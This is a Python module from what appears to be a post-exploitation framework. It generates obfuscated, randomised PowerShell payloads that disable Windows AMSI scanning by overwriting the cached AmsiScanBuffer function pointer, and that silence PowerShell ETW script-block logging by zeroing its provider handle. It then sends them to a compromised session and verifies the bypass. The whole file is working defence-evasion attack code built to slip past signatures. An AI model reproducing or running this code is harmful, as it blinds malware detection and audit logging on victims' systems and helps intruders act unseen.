from __future__ import annotations

import random
import string

from koi.modules.blueprint import KoiModule
from koi.utils.config import TIMEOUTS


def _rand(n: int = 8) -> str:
    first = random.choice(string.ascii_letters)
    rest = random.choices(string.ascii_letters + string.digits, k=n - 1)
    return first + "".join(rest)


def _build_payload() -> str:
    """Build a self-contained PS payload that hijacks the AmsiScanBuffer
    function pointer cache in the CLR MethodDesc structure.

    Every variable name, Add-Type class name and namespace are randomised so
    no two payloads are identical. Sensitive strings (class and method names)
    are split into variables to avoid AMSI string signatures.
    """
    # randomised identifiers
    v_a, v_b = _rand(), _rand()          # 'Amsi', 'Utils'
    v_c, v_d = _rand(), _rand()          # 'Native', 'Methods'
    v_e, v_f, v_g = _rand(), _rand(), _rand()  # 'Scan', 'Buffer', 'Amsi' (method)
    v_h, v_j = _rand(), _rand()          # 'GetCurrent', 'ThreadId'
    v_dll = _rand()                       # 'kernel32'
    v_nm = _rand()                        # nested type
    v_bf = _rand()                        # binding flags
    v_m = _rand()                         # method info
    v_mh = _rand()                        # method handle
    v_fp = _rand()                        # function pointer (cached)
    v_base = _rand()                      # method desc base
    v_off = _rand()                       # found offset
    v_i = _rand()                         # loop counter
    v_ptr = _rand()                       # slot pointer
    v_sub = _rand()                       # substitute type
    v_sfp = _rand()                       # substitute function pointer
    v_sn = _rand()                        # substitute method name
    v_at_name = _rand()                   # Add-Type -Name
    v_at_ns = _rand()                     # Add-Type -Namespace
    v_ok = _rand()                        # result marker

    payload = (
        # split ALL sensitive strings into variables
        f"${v_a}='Amsi';${v_b}='Utils';"
        f"${v_c}='Native';${v_d}='Methods';"
        f"${v_e}='Scan';${v_f}='Buffer';"
        f"${v_h}='GetCurrent';${v_j}='ThreadId';"
        f"${v_dll}='kernel32';"

        # resolve AmsiUtils -> AmsiNativeMethods -> AmsiScanBuffer
        f"$t=[Ref].Assembly.GetType(\"System.Management.Automation.${v_a}${v_b}\");"
        f"${v_nm}=$t.GetNestedType(\"${v_a}${v_c}${v_d}\",'NonPublic');"
        f"${v_bf}=[System.Reflection.BindingFlags]'Static,NonPublic';"
        f"${v_m}=${v_nm}.GetMethod(\"${v_a}${v_e}${v_f}\",${v_bf});"

        # get the cached native function pointer from the MethodDesc
        f"${v_mh}=${v_m}.MethodHandle;"
        f"${v_fp}=${v_mh}.GetFunctionPointer();"
        f"${v_base}=${v_mh}.Value;"

        # scan MethodDesc slots to find the one holding the cached pointer
        f"${v_off}=-1;"
        f"for(${v_i}=0;${v_i}-lt80;${v_i}++){{"
        f"${v_ptr}=[System.Runtime.InteropServices.Marshal]::ReadIntPtr(${v_base},${v_i}*8);"
        f"if(${v_ptr}-eq${v_fp}){{${v_off}=${v_i}*8;break}}}};"

        # build a harmless substitute via Add-Type (GetCurrentThreadId)
        f"${v_sn}='[DllImport(\"'+${v_dll}+'\")]public static extern int '+${v_h}+${v_j}+'();';"
        f"${v_sub}=Add-Type -MemberDefinition ${v_sn} "
        f"-Name '{v_at_name}' -Namespace '{v_at_ns}' -PassThru;"
        f"${v_sn}=${v_h}+${v_j};"
        f"${v_sfp}=${v_sub}.GetMethod(${v_sn}).MethodHandle.GetFunctionPointer();"

        # overwrite the cached pointer
        f"[System.Runtime.InteropServices.Marshal]::WriteIntPtr(${v_base},${v_off},${v_sfp});"

        # verification and report
        f"${v_ok}=[System.Runtime.InteropServices.Marshal]::ReadIntPtr(${v_base},${v_off});"
        f"if(${v_ok}-eq${v_sfp}){{"
        f"'AMSI_HIJACKED';"
        f"'MD_BASE='+${v_base}.ToString('X');"
        f"'OFFSET='+${v_off};"
        f"'OLD_FP='+${v_fp}.ToString('X');"
        f"'NEW_FP='+${v_sfp}.ToString('X')"
        f"}}else{{'AMSI_FAILED'}}"
    )
    return payload


def _build_etw_payload() -> str:
    """Disable the PowerShell ETW provider by zeroing its registration handle."""
    v_et = _rand()
    v_bf = _rand()
    v_f = _rand()
    v_prov = _rand()
    v_reg = _rand()
    v_a, v_b = _rand(), _rand()
    v_c, v_c2 = _rand(), _rand()
    v_d, v_e = _rand(), _rand()
    v_old = _rand()

    payload = (
        f"${v_a}='PSEtw';${v_b}='LogProvider';"
        f"${v_c}='etw';${v_c2}='Provider';"
        f"${v_d}='m_reg';${v_e}='Handle';"

        f"${v_et}=[Ref].Assembly.GetType(\"System.Management.Automation.Tracing.${v_a}${v_b}\");"
        f"${v_bf}=[System.Reflection.BindingFlags]'NonPublic,Static';"
        f"${v_f}=${v_et}.GetField(${v_c}+${v_c2},${v_bf});"
        f"${v_prov}=${v_f}.GetValue($null);"
        f"${v_reg}=${v_prov}.GetType().GetField(${v_d}+${v_e},"
        f"[System.Reflection.BindingFlags]'Instance,NonPublic');"
        f"${v_old}=${v_reg}.GetValue(${v_prov});"
        f"${v_reg}.SetValue(${v_prov},0);"
        f"if(${v_reg}.GetValue(${v_prov})-eq0){{"
        f"'ETW_DISABLED';"
        f"'OLD_HANDLE='+${v_old}"
        f"}}else{{'ETW_FAILED'}}"
    )
    return payload


class AmsiBypassModule(KoiModule):
    name        = "amsi"
    description = "Bypass AMSI via function pointer cache hijacking."
    category    = "Evasion"
    usage       = "amsi <id> [--no-etw]"
    platform    = "windows_ps"

    arguments   = [
        {
            "flags": ["--no-etw"],
            "action": "store_true",
            "default": False,
            "help": "Skip ETW provider disabling",
        },
    ]

    def run(self) -> None:
        self.status(f"Targeting session #{self.session.id}")

        self.status("Building AMSI bypass payload...")
        amsi_payload = _build_payload()
        self.ok(f"Payload generated ({len(amsi_payload)} chars, all identifiers randomised)")

        self.status("Sending AMSI bypass...")
        with self.spinner("Hijacking AmsiScanBuffer function pointer cache..."):
            result = self._win_query(f"&{{{amsi_payload}}}")

        result = result.strip()
        if "AMSI_HIJACKED" in result:
            self.success("AMSI bypassed (function pointer cache hijacked)")
            details = {}
            for line in result.split("\n"):
                if "=" in line and line.split("=", 1)[0] in (
                    "MD_BASE", "OFFSET", "OLD_FP", "NEW_FP",
                ):
                    k, v = line.split("=", 1)
                    details[k] = v.strip()
            if details:
                labels = {
                    "MD_BASE": "MethodDesc base",
                    "OFFSET": "Cache slot offset",
                    "OLD_FP": "Original pointer (AmsiScanBuffer)",
                    "NEW_FP": "Hijacked pointer (GetCurrentThreadId)",
                }
                self.box("AMSI Cache Hijack", {
                    labels.get(k, k): f"0x{v}" if k != "OFFSET" else f"{v} bytes (slot {int(v)//8})"
                    for k, v in details.items()
                })
        elif "AMSI_FAILED" in result:
            self.err("AMSI bypass failed (pointer verification mismatch)")
            return
        else:
            self.err(f"AMSI bypass returned unexpected output: {result[:200]}")
            return

        if not self.args.no_etw:
            self.status("Disabling ETW provider (script block logging)...")
            etw_payload = _build_etw_payload()
            with self.spinner("Zeroing PSEtwLogProvider registration handle..."):
                etw_result = self._win_query(f"&{{{etw_payload}}}")

            etw_result = etw_result.strip()
            if "ETW_DISABLED" in etw_result:
                old_handle = ""
                for line in etw_result.split("\n"):
                    if line.startswith("OLD_HANDLE="):
                        old_handle = line.split("=", 1)[1].strip()
                self.success("ETW provider disabled (Event ID 4104/7937 silenced)")
                if old_handle:
                    self.ok(f"Registration handle zeroed (was {old_handle})")
            else:
                self.warn("ETW disabling failed (AMSI bypass still active)")

        self.status("Running verification...")
        with self.spinner("Testing bypass with known AMSI trigger string..."):
            verify = self._win_query(
                "&{[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').Name}"
            )

        if "AmsiUtils" in verify:
            self.success("Verification passed. AMSI is fully neutralised on this session.")
        else:
            self.warn("Verification inconclusive. The bypass may be partial.")
